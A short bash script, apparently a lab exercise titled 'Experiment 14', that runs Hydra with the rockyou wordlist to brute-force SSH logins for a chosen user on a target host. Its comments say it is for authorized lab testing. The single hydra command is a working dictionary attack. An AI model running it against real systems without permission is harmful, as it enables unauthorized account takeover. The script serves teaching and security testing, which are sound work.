#!/bin/bash
# Experiment 14: Cracking the Password Using Hydra
# Aim: Demonstrate dictionary-based login credential testing against an authorized lab service.
# WARNING: Use only against systems you own or have explicit written permission to test.

TARGET="${1:-192.168.1.10}"
USER="${2:-admin}"
WORDLIST="${3:-/usr/share/wordlists/rockyou.txt}"

hydra -l "$USER" -P "$WORDLIST" "ssh://$TARGET"
